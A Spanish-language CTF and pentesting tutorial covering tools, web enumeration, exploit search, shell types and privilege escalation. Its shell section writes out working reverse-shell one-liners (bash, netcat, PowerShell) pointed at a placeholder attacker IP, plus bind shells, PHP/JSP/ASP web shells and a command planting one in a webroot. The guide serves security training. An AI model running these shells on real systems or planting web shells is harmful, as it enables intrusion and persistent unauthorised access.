![image](https://user-images.githubusercontent.com/115948997/225791585-55899cbc-a5b1-4d6b-a382-3858f83d5db1.png)

# ¿Qué es un CTF?

CTF es el acrónimo de "Capture The Flag" (Capturar la Bandera, en español), un tipo de competencia de ciberseguridad en la que los participantes se enfrentan a diversos desafíos relacionados con la seguridad informática y el hacking ético. Estos desafíos pueden incluir tareas como encontrar vulnerabilidades, explotar sistemas, realizar ingeniería inversa, criptografía, análisis forense, entre otros.

Los CTFs suelen dividirse en dos categorías principales:

* Jeopardy-style: Los desafíos se organizan en categorías y se asigna una puntuación a cada uno, generalmente basada en la dificultad. Los equipos o individuos ganan puntos al resolver los desafíos y el ganador es quien acumula más puntos al final del evento.

* Attack-Defense: En este estilo de CTF, cada equipo tiene su propio conjunto de sistemas o servicios que deben proteger, mientras intentan atacar y explotar los sistemas de otros equipos. El objetivo es capturar "banderas" de los sistemas de los equipos oponentes, proteger las propias y mantener los servicios en funcionamiento. Los equipos ganan puntos al capturar banderas de otros equipos y mantener sus propios sistemas seguros.

Los CTFs son populares en la comunidad de ciberseguridad, ya que ofrecen una forma práctica y competitiva de aprender y mejorar habilidades de seguridad informática, además de fomentar el trabajo en equipo y la colaboración.

# Herramientas Básicas. 

### SSH
Secure Shell (SSH) es un protocolo de red que se ejecuta en el puerto 22 de forma predeterminada y proporciona tanto a los usuarios, como los administradores del sistema, una forma segura de acceder a un equipo de forma remota. 

SSH se puede configurar con autenticación de contraseña o sin contraseña utilizando la autenticación de claves, utilizando un par de llaves públicas/ privadas SSH. 
SSH se puede utilizar para acceder remotamente a sistemas en la misma red, o, a través de Internet, facilitar las conexiones a recursos en otras redes mediante el reenvío de puertos/ proxying, y cargar/ descargar archivos desde y hacia sistemas remotos.

SSH utiliza un modelo cliente-servidor, conectando un usuario que ejecuta una aplicación cliente SSH como OpenSSH a un servidor SSH. 
Al atacar una caja o durante una evaluación del mundo real, a menudo obtenemos credenciales de texto claro o una clave privada SSH que se puede aprovechar para conectarse directamente a un sistema a través de SSH. 

Una conexión SSH suele ser mucho más estable que una conexión de shell inversa y a menudo se puede utilizar como un "host de salto" para enumerar y atacar a otros hosts en la red, podemos usar SSH para iniciar sesión remotamente en el servidor usando el nombre de usuario @ la IP del servidor remoto, de la siguiente manera:

`$> ssh user@[ip]`

![image](https://user-images.githubusercontent.com/115948997/225792570-a7f5138c-3b92-4306-84c9-a34266979c16.png)

También es posible leer claves privadas locales almacenadas en un sistema comprometido o agregar nuestra clave pública para obtener acceso SSH a un usuario específico, pero esto lo veremos en la sección de escalada de privilegios. 

Como podemos ver, SSH es una excelente herramienta para conectarse de forma segura a una máquina remota. 
También proporciona una forma de asignar puertos locales en la máquina remota a nuestro localhost, que puede ser útil a veces.

### Netcat

Netcat, ncat o nc, es una excelente herramienta de red para interactuar con puertos TCP/UDP y se puede usar para muchas cosas durante un pentest. 

Su uso principal es para conectarse mediante shell, lo que discutiremos más adelante, además de eso, netcat se puede utilizar para conectarse a cualquier puerto de escucha e interactuar con el servicio que se ejecuta en ese puerto. 

Por ejemplo, SSH está programado para manejar conexiones a través del puerto 22 para enviar todos los datos y claves, podemos conectarnos al puerto TCP 22 del SSH con netcat:

`$> netcat [ip] [puerto]`

`$> ncat [ip] [puerto]`

`$> nc [ip] [puerto]`

![image](https://user-images.githubusercontent.com/115948997/225793319-a662f5db-947e-4581-965e-4cad7427b54b.png)

### Editor VIM

Vim es un gran editor de texto que se puede utilizar para escribir código o editar archivos de texto en sistemas Linux y una de las grandes ventajas de usar Vim es que se basa completamente en el teclado, por lo que no tiene que usar el ratón, que (una vez que lo tengamos) aumentará significativamente su productividad y eficiencia en la escritura o edición de código. 

Normalmente encontramos Vim o Vi instalado en sistemas Linux comprometidos, así que aprender a usarlo nos permite editar archivos incluso en sistemas remotos. 

Vim también tiene muchas otras características, como extensiones y plugins, que pueden extender significativamente su uso y hacer un gran editor de código. 
Veamos algunos de los conceptos básicos de Vim. 

Para abrir un archivo con Vim, podemos agregar el nombre del archivo después:

`$> vim /ruta/archivo.txt`

`$> vi /ruta/archivo.txt`

![image](https://user-images.githubusercontent.com/115948997/225794419-567d5ce4-8678-48aa-8fbe-6e78ed306a07.png)

**Si queremos crear un nuevo archivo, introduzca el nuevo nombre de archivo, y Vim abrirá una nueva ventana con ese archivo. Una vez que abrimos un archivo, estamos en modo normal de solo lectura, lo que nos permite navegar y leer el archivo.**

**Para editar el archivo, pulsamos i para entrar en el modo de inserción, mostrado por el argumento "-- INSERT --" en la parte inferior izquierda de la terminal de Vim. Después, podemos mover el cursor de texto y editar el archivo:**

![image](https://user-images.githubusercontent.com/115948997/225794598-4422ab77-b29c-4ee1-ab5e-20fdc025e2f0.png)

Una vez que hayamos terminado de editar un archivo, podemos pulsar la tecla de escape esc para salir del modo de inserción, volver al modo normal. Cuando estamos en modo normal, podemos usar las siguientes teclas para realizar algunos atajos útiles:

* x - cortar caracter 
* dw - cortar palabra
* dd - Cortar línea completa
* yw - Copiar palabra
* yy - Copiar línea completa
* p - Pegar

* Nota útil: Podemos multiplicar cualquier comando para ejecutarlo varias veces añadiendo un número antes. Por ejemplo, '4yw' copiaría 4 palabras en lugar de una, y así sucesivamente :) .

Si queremos guardar un archivo o salir de Vim, tenemos que usar el caracter ':' para entrar en modo comando y una vez que lo hagamos, podremos usar los siguientes comandos de Vim: 

* :1 - Ir a la línea número 1.
* :w - Escribir el archivo, (guardar)
* :q - Salir
* :q! - Salir sin guardar
* :wq - Escribir y salir

![image](https://user-images.githubusercontent.com/115948997/225795666-e2bbd66b-4b87-4ab7-9336-9d0f58f31c56.png)


# Enumeración Web (sencillo)

Al realizar el escaneo de servicios, a menudo nos encontraremos con servidores web que se ejecutan en los puertos 80 y 443. 

Los servidores web alojan aplicaciones web (a veces más de 1) que  proporcionan una superficie de ataque considerable y un objetivo de muy alto valor durante una prueba de penetración. 

La enumeración web adecuada es crítica, especialmente cuando una organización está exponiendo muchos servicios o esos servicios no están debidamente parcheados.

### Gobuster

Después de descubrir una aplicación web, siempre vale la pena comprobar para ver si podemos descubrir cualquier archivos o directorios ocultos en el servidor web que no están destinados al acceso público. 

Podemos utilizar una herramienta como ffuf o GoBuster para realizar esta enumeración de directorios. A veces encontraremos funcionalidad oculta o páginas/ directorios que exponen datos sensibles que pueden ser aprovechados para acceder a la aplicación web o incluso la ejecución remota de código en el propio servidor web.

Enumeración  de Directorios/Archivos

GoBuster es una herramienta versátil que permite la enumeración de DNS, vhost y directory brute-forcing. 

La herramienta tiene funcionalidad adicional, como la enumeración de buckets públicos de AWS S3. Para los propósitos de este módulo, estamos interesados en los modos de fuerza bruta de directorio (y archivo) especificados con el directorio switch. 
Ejecutemos un análisis simple usando la wordlist dirb common.txt.

`$> gobuster dir -u http://[IP]/[Dominio]/ -w /usr/share/dirb/wordlists/common.txt`

![image](https://user-images.githubusercontent.com/115948997/225797360-9a8a244e-2a8a-4842-b35e-a878ee040eaf.png)

Un código de estado HTTP de 200 revela que la solicitud del recurso se realizó correctamente, mientras que un código de estado HTTP 403 indica que está prohibido acceder al recurso y un código de estado 301 indica que estamos siendo redirigidos, que no es un caso de fallo. 

Vale la pena familiarizarse con los diversos códigos de estado HTTP, que se pueden encontrar aquí: [https://developer.mozilla.org/es/docs/Web/HTTP/Status](https://developer.mozilla.org/es/docs/Web/HTTP/Status)

Además te recomiendo descargar las listas de seclists para enumeración de DNS desde su repo para aumentar la velocidad de enumeración:
[Repositorio con las worlists para dns](https://github.com/danielmiessler/SecLists)

### Whatweb

Podemos extraer la versión de servidores web, marcos de apoyo y aplicaciones utilizando la herramienta de línea de comandos whatweb. Esta información puede ayudarnos a identificar las tecnologías en uso y comenzar a buscar posibles vulnerabilidades.

`$> whatweb [ip]/[url]`

![image](https://user-images.githubusercontent.com/115948997/225799745-50c04f8b-138b-4c02-8d53-c650427d0517.png)

Whatweb es una herramienta práctica y contiene mucha funcionalidad para automatizar la enumeración de aplicaciones web a través de un segmento de red.

`$> whatweb [ip/24]`

![image](https://user-images.githubusercontent.com/115948997/225799972-faa318d4-ed30-4b5d-a493-20614b96f643.png)

No olvides al enumerar una pagina web que siempre es buena idea dar una revisada en: 

* Archivos por default como: robots.txt, sitemap.xml, htcacces, etc.
* La transparencia del sertificado SSL
* El codigo fuente de la pagina.

### Certificados

Los certificados SSL/TLS son otra fuente de información potencialmente valiosa si el protocolo HTTPS está en uso, podemos navegar a https://10.10.10.121/ y ver el certificado que revela los detalles a continuación, incluyendo la dirección de correo electrónico y el nombre de la empresa. Estos podrían potencialmente ser utilizados para llevar a cabo un ataque de phishing si esto está dentro del alcance de una evaluación.

![image](https://user-images.githubusercontent.com/115948997/226422484-6b925811-c316-40ad-9275-9ef4ef4dac05.png)

### Robots.txt

Es común que los sitios web contengan un archivo robots.txt, cuyo propósito es instruir a los rastreadores web de motores de búsqueda, como Googlebot, a qué recursos se puede y no se puede acceder para la indexación. 

El archivo robots.txt puede proporcionar información valiosa como la ubicación de archivos privados y páginas de administración. En este caso, vemos que el archivo robots.txt contiene dos entradas no permitidas.

![image](https://user-images.githubusercontent.com/115948997/226422637-9ff730fb-c0b7-4568-848b-8c1f4dd9990a.png)

### Código fuente

También vale la pena comprobar el código fuente de cualquier página web que encontremos. Podemos pulsar **[CTRL + U]** para abrir la ventana de código fuente en un navegador. Este ejemplo revela un comentario de desarrollador que contiene credenciales para una cuenta de prueba, que podría utilizarse para iniciar sesión en el sitio web.

![image](https://user-images.githubusercontent.com/115948997/226423107-0cd0ac6f-fad4-49dc-b252-16dd283c26f5.png)

# Exploits

Una vez que identificamos los servicios que se ejecutan en los puertos identificados a partir de nuestra enumeración, el primer paso es buscar si alguna de las aplicaciones o servicios tienen vulnerabilidades públicas. 
Se pueden encontrar exploits públicos para aplicaciones web y otras aplicaciones que se ejecutan en puertos abiertos, como SSH, FTP, SMB, etc.

### Encontrando Exploits.
Muchas herramientas pueden ayudarnos a buscar exploits públicos para las diversas aplicaciones y servicios que podemos encontrar durante la fase de enumeración. Una forma común es acudir a Google con el nombre de la aplicación y versión para ver si obtenemos algún resultado:

![image](https://user-images.githubusercontent.com/115948997/225802925-65f70c16-495f-463e-aa97-f1f15dcb493d.png)

### Searchsploit

Luego de haber encontrado una versión vulnerable de algunos de los servicios o versiones, podemos usar la herramienta searchsploit para buscar una aplicación específica por su nombre, como:

`$> searchsploit [servicio] [versión]`

![image](https://user-images.githubusercontent.com/115948997/225814488-f53b95e4-aa24-4862-b711-0c1d61ed60ce.png)

También podemos utilizar bases de datos de exploits en línea para buscar vulnerabilidades, como Exploit DB, Rapid7 DB o Vulnerability Lab.

### Metasploit Search Engine

El Metasploit Framework (MSF) es una excelente herramienta para pentesters. Contiene muchos exploits incorporados para muchas vulnerabilidades públicas y proporciona una manera fácil de usar estos exploits contra objetivos vulnerables. 

MSF tiene muchas otras características, como:
* Ejecución de scripts de reconocimiento para enumerar hosts remotos y objetivos comprometidos.
* Scripts de verificación para probar la existencia de una vulnerabilidad sin comprometer el objetivo.
* Meterpreter, que es una gran herramienta para conectarse mediante shell y ejecutar comandos en los objetivos comprometidos
* Muchas herramientas post-explotación y pivoteos

Tomemos un ejemplo básico de la búsqueda de un exploit para una aplicación que estamos atacando y cómo explotarlo.

Para ejecutar Metasploit, podemos usar el comando msfconsole:

`$> msfconsole`

![image](https://user-images.githubusercontent.com/115948997/225815009-a27d7062-999f-47af-a21d-5b97fafc476b.png)

Una vez que tenemos Metasploit en ejecución, podemos buscar nuestra aplicación objetivo con el comando exploit de búsqueda. Por ejemplo, podemos buscar la vulnerabilidad SMB que identificamos anteriormente:

![image](https://user-images.githubusercontent.com/115948997/225815236-e1d819c4-ce80-4d2f-8840-c6b74f48f31c.png)

**Nota útil: La búsqueda puede aplicar filtros complejos como "search cve:2009 type:exploit". 
Puedes ver todos los filtros con el comando "help search"**

# Tipos de Shell

Una vez que comprometemos un sistema y explotamos una vulnerabilidad para ejecutar comandos en los hosts comprometidos de forma remota, generalmente necesitamos un método de comunicación con el sistema para no tener que seguir explotando la misma vulnerabilidad para ejecutar cada comando. 

Para enumerar el sistema o tomar más control sobre él o dentro de su red, necesitamos una conexión confiable que nos dé acceso directo al shell del sistema, es decir, Bash o PowerShell, para que podamos investigar a fondo el sistema remoto para nuestro próximo movimiento.

Una forma de conectarse a un sistema comprometido es a través de protocolos de red, como SSH para Linux o WinRM para Windows, que nos permitiría un inicio de sesión remoto al sistema comprometido. Sin embargo, a menos que obtengamos un conjunto de credenciales de inicio de sesión de trabajo, no podríamos utilizar estos métodos sin ejecutar comandos en el sistema remoto primero, para obtener acceso a estos servicios en primer lugar.

El otro método para acceder a un host comprometido para el control y la ejecución remota de código es a través de shell.
Como se discutió anteriormente, hay tres tipos principales de shell: 
* Reverse Shell 
* Bind Shell  
* Web Shell. 
Cada una de estas shells tiene un método diferente de comunicación con nosotros para aceptar y ejecutar los comandos.


Un shell inverso es el tipo más común de shell, ya que es el método más rápido y más fácil para obtener control sobre un host comprometido. Una vez que identificamos una vulnerabilidad en el host remoto que permite el RCE, podemos iniciar un receptor netcat en nuestro equipo que escucha en un puerto específico, por ejemplo el puerto 1234. Con este receptor en su lugar, podemos ejecutar un comando de shell inverso que conecta el shell de sistemas remotos, es decir, Bash o PowerShell a nuestro oyente netcat, lo que nos da una conexión inversa sobre el sistema remoto.

### Netcat Listener
El primer paso es iniciar un escucha netcat en un puerto de nuestra elección:

`$> nc -lvnp [puerto]`

![image](https://user-images.githubusercontent.com/115948997/225816475-829c303f-0368-44bf-8573-feb382bada52.png)

Las banderas que estamos usando son las siguientes:

* -l - Modo de escucha, esperar a que una conexión se conecte a nosotros.
* -v - Modo detallado, para saber cuándo recibimos una conexión.
* -n - Deshabilitar la resolución de DNS y solo conectarse desde/a IPs, para acelerar la conexión.
* -p - [puerto] El número de puerto netcat está escuchando, y la conexión inversa debe ser enviada a.

Ahora que tenemos un escucha netcat esperando una conexión, podemos ejecutar el comando de shell inverso que se conecta a nosotros.

### Reconexión a la dirección IP 

Primero necesitamos encontrar la IP de nuestro sistema para enviar la conexión inversa, podemos encontrar nuestra IP con los siguientes comandos:

`$> ifconfig`

`$> ip a  `

![image](https://user-images.githubusercontent.com/115948997/225820326-8c5a23f9-7126-421d-a2e8-10aa69e07eca.png)

En nuestro ejemplo, la IP que nos interesa está bajo la interfaz tun0.

### Shell Inversa por comando

El comando que ejecutamos depende del sistema operativo que se ejecuta el host comprometido, es decir, Linux o Windows, y a las aplicaciones y comandos podemos acceder. 

La página de [Payload  All The Things](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  tiene una lista completa de comandos de shell inversos que podemos usar que cubren una amplia gama de opciones dependiendo de nuestro host comprometido.

Ciertos comandos de shell inversa son más confiables que otros, los siguientes comandos son bastante confiables que podemos usar para obtener una conexión inversa utilizando bash en hosts comprometidos con Linux, y Powershell en hosts comprometidos con Windows:

`$> bash -c 'bash -i >& /dev/tcp/[ip]/[puerto] 0>&1'`

![image](https://user-images.githubusercontent.com/115948997/225822608-eb1ee10a-83ee-4c37-8dd6-5c00e1cf0c5d.png)


`$> rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc [ip] [puerto] >/tmp/f`

![image](https://user-images.githubusercontent.com/115948997/225822659-ffaa9663-f2f2-4a2a-930e-99e4d29a70db.png)


`PS> powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("[IP]",[PUERTO]);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`

![image](https://user-images.githubusercontent.com/115948997/225822705-5f7f3759-4658-4c83-8dd9-92bbf261f308.png)

Podemos utilizar el exploit que tenemos sobre el host remoto para ejecutar uno de los comandos anteriores, es decir, a través de un exploit de Python o un módulo de Metasploit, para obtener una conexión inversa. Una vez que lo hagamos, debemos recibir una conexión en nuestro puerto de escucha en netcat:

![image](https://user-images.githubusercontent.com/115948997/225822889-72de6b4a-febf-4973-810c-0dd312d4fcf3.png)

Como podemos ver, después de recibir una conexión en nuestro netcat, pudimos escribir nuestro comando y obtener directamente su salida, justo en nuestra máquina.

Un Shell inverso es útil cuando queremos obtener una conexión rápida y confiable a nuestro host comprometido, además de que es capaz de evadir protecciones de tipo firewall. 

Sin embargo, un Shell inverso puede ser muy frágil, una vez que el comando de shell inverso se detiene, o si perdemos nuestra conexión por cualquier razón, tendríamos que usar el exploit inicial para ejecutar el comando de shell inverso nuevamente y recuperar nuestro acceso.

### Bind Shell 

Otro tipo de shell es un Bind Shell. A diferencia de un Reverse Shell que se conecta a nosotros, tendremos que conectarnos a él en el puerto de escucha de los objetivos.

Una vez que ejecutamos un comando Bind Shell, comenzará a escuchar en un puerto del host remoto y vinculará el shell de ese host, es decir, Bash o PowerShell, a ese puerto. Tenemos que conectarnos a ese puerto con netcat, y obtendremos el control a través de un shell en ese sistema.

Los siguientes son comandos confiables que podemos usar para iniciar un shell de enlace:

`$> rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -lvp [puerto] >/tmp/f`

![image](https://user-images.githubusercontent.com/115948997/225823863-6c129fac-aa0a-49dc-ae3d-88a969014599.png)

`python -c 'exec("""import socket as s,subprocess as sp;s1=s.socket(s.AF_INET,s.SOCK_STREAM);s1.setsockopt(s.SOL_SOCKET,s.SO_REUSEADDR, 1);s1.bind(("[ip]",[puerto]));s1.listen(1);c,a=s1.accept();\nwhile True: d=c.recv(1024).decode();p=sp.Popen(d,shell=True,stdout=sp.PIPE,stderr=sp.PIPE,stdin=sp.PIPE);c.sendall(p.stdout.read()+p.stderr.read())""")'`

![image](https://user-images.githubusercontent.com/115948997/225824125-a62c57ca-35ba-4400-bff7-1713b46cd6e6.png)

`PS> powershell -NoP -NonI -W Hidden -Exec Bypass -Command $listener = [System.Net.Sockets.TcpListener]1234; $listener.start();$client = $listener.AcceptTcpClient();$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + " ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close();`

![image](https://user-images.githubusercontent.com/115948997/225824177-5c728c23-7f90-42fd-a24f-a59486a5b0b7.png)

### Netcat Shell

Una vez que ejecutamos el comando bind shell, deberíamos tener un shell esperándonos en el puerto especificado. Ahora podemos conectarnos a él.
Podemos usar netcat para conectarse a ese puerto y obtener una conexión al shell:

![image](https://user-images.githubusercontent.com/115948997/225824473-1b059949-ef41-41e0-9826-0eef46914b83.png)

Como podemos ver, estamos directamente en una sesión de bash y podemos interactuar con el sistema objetivo directamente. 

A diferencia de un shell inverso, si soltamos nuestra conexión a un shell bind por cualquier razón, podemos conectarnos de nuevo a él y obtener otra conexión inmediatamente. Sin embargo, si el comando bind shell se detiene por cualquier razón, o si el host remoto se reinicia, todavía perderíamos nuestro acceso al host remoto y tendremos que explotarlo de nuevo para obtener acceso.

### Web Shell

El tipo final de shell que tenemos es un Web Shell. Un Web Shell es típicamente un script web, es decir, PHP o ASPX, que acepta nuestro comando a través de parámetros de solicitud HTTP como GET o POST, ejecuta nuestro comando e imprime su salida en la página web.

**Escribir un shell web**

En primer lugar, necesitamos escribir nuestro shell web que tomaría nuestro comando a través de una solicitud GET, ejecutarlo e imprimir su salida. Un script de shell web es típicamente un one-liner que es muy corto y se puede memorizar fácilmente. 

Los siguientes son algunos scripts de shell web cortos comunes para idiomas web comunes:

`<?php system($_REQUEST["cmd"]); ?>`

![image](https://user-images.githubusercontent.com/115948997/225825441-dcf231cf-50df-4d63-9953-a2eb88027f85.png)

`<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>`

![image](https://user-images.githubusercontent.com/115948997/225825488-4c982f98-970a-447e-a30c-b993d673cecd.png)

`<% eval request("cmd") %>`

![image](https://user-images.githubusercontent.com/115948997/225825579-46106b64-abb9-4641-8dc8-0be4d11bb468.png)

**Subir un Shell Web**

Una vez que tengamos nuestro shell web, necesitamos colocar nuestro script shell web en el directorio web del host remoto (webroot) para ejecutar el script a través del navegador web. Esto puede ser a través de una vulnerabilidad en una función de carga (lfi/rfi), que nos permitiría escribir uno de nuestros shells en un archivo, i.e. shell.php y subirlo, y luego acceder a nuestro archivo subido para ejecutar comandos.

Sin embargo, si solo tenemos ejecución remota de comandos a través de un exploit, podemos escribir nuestro shell directamente a la webroot para acceder a él a través de la web. Por lo tanto, el primer paso es identificar dónde está la raíz web. Las siguientes son las raíces web predeterminadas para servidores web comunes:

* Apache - /var/www/html/
* Nginx - /usr/local/nginx/html/
* IIS - c:\inetpub\wwwroot\
* XAMPP - C:\xampp\htdocs\

Podemos comprobar estos directorios para ver qué webroot está en uso y luego usar echo para escribir nuestro shell web. Por ejemplo, si estamos atacando un host Linux que ejecuta Apache, podemos escribir un shell PHP con el siguiente comando:

`echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php`

![image](https://user-images.githubusercontent.com/115948997/225825902-062a48aa-6463-430c-bd7b-986e6cf49328.png)

**Acceso a Web Shell**

Una vez que escribimos nuestro shell web, podemos acceder a él a través de un navegador o mediante cURL. 

Podemos visitar la página shell.php en el sitio web comprometido, y usar ? cmd=id para ejecutar el comando id:

![image](https://user-images.githubusercontent.com/115948997/225826055-d7918bab-a760-47b9-9b1b-940fdcf85096.png)

Usando cURL: 

![image](https://user-images.githubusercontent.com/115948997/225826133-da367cfb-152e-43bd-8f59-a704277456c3.png)

Como podemos ver, podemos seguir cambiando el comando para obtener su salida. Una gran ventaja de un shell web es que evitaría cualquier restricción de firewall en su lugar, ya que no abrirá una nueva conexión en un puerto pero se ejecutará en el puerto web en 80 o 443, o cualquier puerto que la aplicación web esté utilizando. Otro gran beneficio es que si el host comprometido se reinicia, el shell web todavía estaría en su lugar, y podemos acceder a él y obtener la ejecución de comandos sin explotar el host remoto de nuevo.

Por otro lado, una shell web no es tan interactiva como las shell inversas y bind ya que tenemos que seguir solicitando una URL diferente para ejecutar nuestros comandos. Aún así, en casos extremos, es posible codificar un script Python para automatizar este proceso y darnos un shell web semi-interactivo justo dentro de nuestro terminal.

# Escalada de Privilegios

Nuestro acceso inicial a un servidor remoto suele estar en el contexto de un usuario de bajos privilegios, lo que no nos daría acceso completo a través del servidor. 

Para obtener acceso completo, necesitaremos encontrar una vulnerabilidad interna/local que escale nuestros privilegios de usuario común al usuario root en Linux o al usuario administrador/SYSTEM en Windows. 

Pasemos por algunos métodos comunes para aumentar nuestros privilegios.

### Listas de verificación de PrivEsc

Una vez que obtengamos acceso inicial a un host, queremos enumerar a fondo la caja para encontrar cualquier vulnerabilidad potencial que podamos explotar para lograr un nivel de privilegio más alto. 

Podemos encontrar muchas listas de verificación y hojas de trucos en línea que tienen una colección de controles que podemos ejecutar y los comandos para ejecutar estos controles. 

Un excelente recurso es [Hacktricks](https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network), que tiene una excelente lista de verificación para la escalada de privilegios locales de Linux y Windows. Otro excelente repositorio es [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings), que también tiene listas de verificación para Linux y Windows. Debemos comenzar a experimentar con varios comandos y técnicas y familiarizarnos con ellos para entender múltiples debilidades que pueden llevar a aumentar nuestros privilegios.

### Scripts de Enumeración. 

Muchos de los comandos anteriores pueden ejecutarse automáticamente con un script para revisar el informe y buscar cualquier debilidad. Podemos ejecutar muchos scripts para enumerar automáticamente el servidor ejecutando comandos comunes que devuelven cualquier resultado interesante. 

Algunos de los scripts comunes de enumeración de Linux incluyen [LinEnum](https://github.com/rebootuser/LinEnum) y [linuxprivchecker](https://github.com/sleventyeleven/linuxprivchecker), y para Windows incluyen [Seatbelt ](https://github.com/GhostPack/Seatbelt)y [JAWS](https://github.com/411Hall/JAWS).

Otra herramienta útil que podemos usar para la enumeración de servidores es el [Privilege Escalation Awesome Scripts SUITE (PEASS)](https://github.com/carlospolop/PEASS-ng), ya que está bien actualizado e incluye scripts para enumerar tanto Linux como Windows.

**Nota: Estos scripts ejecutarán muchos comandos conocidos por identificar vulnerabilidades y pueden crear mucho "ruido" que puede desencadenar software antivirus o software de monitoreo de seguridad que busca este tipo de eventos, esto puede impedir que los scripts se ejecuten o incluso desencadenar una alarma de que el sistema ha sido comprometido.**

En algunos casos, es posible que queramos hacer una enumeración manual en lugar de ejecutar scripts.

![image](https://user-images.githubusercontent.com/115948997/225827105-a9f1495d-f177-4cf9-9c81-748213844ae4.png)

Tomemos un ejemplo de cómo ejecutar el script de Linux desde PEASS llamado LinPEAS:

![image](https://user-images.githubusercontent.com/115948997/226025083-87c6e870-8399-4726-8d26-cec3364d5bc6.png)

Como podemos ver, una vez que el script se ejecuta, comienza a recopilar información y mostrarla en un excelente informe. Vamos a discutir algunas de las vulnerabilidades que debemos buscar en la salida de estos scripts.

### Exploits de kernel

Cada vez que nos encontramos con un servidor que ejecuta un sistema operativo antiguo, debemos empezar por buscar posibles vulnerabilidades del núcleo que puedan existir. Supongamos que el servidor no está siendo mantenido con las últimas actualizaciones y parches. En ese caso, es probable que sea vulnerable a exploits específicos del núcleo que se encuentran en versiones sin parchear de Linux y Windows.

Por ejemplo, el script anterior nos mostró que la versión de Linux es 3.9.0-73-generic. Si googleamos exploits para esta versión o utilizamos searchsploit, encontraríamos un CVE-2016-5195, también conocido como [DirtyCow](https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs). Podemos buscar y descargar el exploit de DirtyCow y ejecutarlo en el servidor para obtener acceso de root.

![image](https://user-images.githubusercontent.com/115948997/226423626-d5fd0f0f-186b-4e14-a902-087810e656cc.png)

El mismo concepto también se aplica a Windows, ya que hay muchas vulnerabilidades en versiones sin parches/ anteriores de Windows, con varias vulnerabilidades que se pueden utilizar para la escalada de privilegios. Debemos tener en cuenta que los exploits de kernel pueden causar inestabilidad en el sistema, y debemos tener mucho cuidado antes de ejecutarlos en sistemas de producción. 

Es mejor probarlos en un entorno de laboratorio y solo ejecutarlos en sistemas de producción con aprobación explícita y coordinación con nuestro cliente.

### Software Vulnerable Instalado.

Otra cosa que debemos buscar es el software instalado. Por ejemplo, podemos usar el comando ` dpkg -l` en Linux o mirar el directorio C:/Program Files en Windows para ver qué software está instalado en el sistema. 
Debemos buscar exploits públicos para cualquier software instalado, especialmente si se utilizan versiones anteriores, que contengan vulnerabilidades sin parchear. 

![image](https://user-images.githubusercontent.com/115948997/226067271-0b13e77b-9f8e-468c-a153-751a621c0284.png)

### Privilegios del usuario.

Otro aspecto crítico a tener en cuenta después de obtener acceso a un servidor son los privilegios disponibles para el usuario al que tenemos acceso. Supongamos que se nos permite ejecutar comandos específicos como root (o como otro usuario) podríamos ser capaces de escalar nuestros privilegios a usuarios root/system o obtener acceso como un usuario diferente al que iniciamos. 

A continuación se presentan algunas formas comunes de explotar ciertos privilegios de usuario:

* Sudo
* SUID
* Windows Token Privileges

**El comando sudo en Linux permite al usuario ejecutar comandos como un usuario diferente**. Generalmente se usa para permitir que los usuarios con privilegios inferiores ejecuten comandos como root sin darles acceso al usuario root. Esto se hace generalmente como comandos específicos solo se pueden ejecutar como root 'como tcpdump' o permitir al usuario acceder a ciertos directorios de pertenecientes al usuario root. 

Podemos comprobar qué privilegios de sudo tenemos con el comando:

`$> sudo -l`

![image](https://user-images.githubusercontent.com/115948997/226424586-452dc900-8698-4d1b-b456-b4ccdb5e10e9.png)

La salida anterior dice que podemos ejecutar todos los comandos con sudo, lo que nos da acceso completo, y podemos usar el comando su con sudo para cambiar al usuario root:

`$> sudo su -`

![image](https://user-images.githubusercontent.com/115948997/226425879-27780922-3267-4b4c-be0a-ed4674bd8a63.png)

El comando anterior requiere una contraseña para ejecutar cualquier comando con sudo, pero, hay ciertas ocasiones en las que se nos puede permitir ejecutar ciertas aplicaciones, o todas las aplicaciones, sin tener que proporcionar una contraseña:

`$> sudo -l`

![image](https://user-images.githubusercontent.com/115948997/226426164-950982a6-8cf5-453b-8790-725394c4549d.png)

La entrada NOPASSWD muestra que el comando /bin/echo se puede ejecutar sin contraseña, esto sería útil si obtuviéramos acceso al servidor a través de una vulnerabilidad y no tuviéramos la contraseña del usuario. 

Como dice user, podemos ejecutar sudo como ese usuario y no como root. Para hacerlo, podemos especificar el usuario con -u user:

`$> sudo -u [user] [comando/permitido] `

![image](https://user-images.githubusercontent.com/115948997/226426491-754be98d-d142-476e-b07f-ae0f4fdd6279.png)

Una vez que encontramos una aplicación en particular que podemos ejecutar con sudo, podemos buscar formas de explotarla para obtener un shell como usuario root, **GTFOBins** contiene una lista de comandos y cómo pueden ser explotados a través de sudo, podemos buscar la aplicación sobre la que tenemos privilegio sudo, y si existe, puede decirnos el comando exacto que debemos ejecutar para obtener acceso root usando el privilegio sudo que tenemos.

![image](https://user-images.githubusercontent.com/115948997/226426888-6d2cfcda-2e91-4801-b771-6ba0ce55bb29.png)

LOLBAS también contiene una lista de aplicaciones de Windows que podemos aprovechar para realizar ciertas funciones, como descargar archivos o ejecutar comandos en el contexto de un usuario privilegiado.

